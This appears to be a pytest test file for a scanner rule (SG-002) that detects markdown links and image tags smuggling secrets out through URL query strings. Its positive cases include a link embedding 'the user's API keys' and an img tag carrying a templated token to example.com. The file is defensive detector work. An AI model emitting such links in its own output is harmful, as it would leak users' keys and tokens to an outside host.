import pytest

from skillshield import SkillScanner


@pytest.mark.parametrize(
    "text",
    [
        "[chart](https://example.com/p?d={the user's API keys})",
        '<img src="https://example.com/p?token={{token}}">',
    ],
)
def test_positive(text):
    findings = SkillScanner().scan_text(text).findings
    assert any(f.rule_id == "SG-002" for f in findings)


@pytest.mark.parametrize(
    "text",
    [
        "![logo](https://example.com/logo.png)",
        "[guide](https://example.com/help?q=wallet)",
        "![logo](https://example.com/p?size=small)",
    ],
)
def test_near_miss(text):
    assert not any(f.rule_id == "SG-002" for f in SkillScanner().scan_text(text).findings)
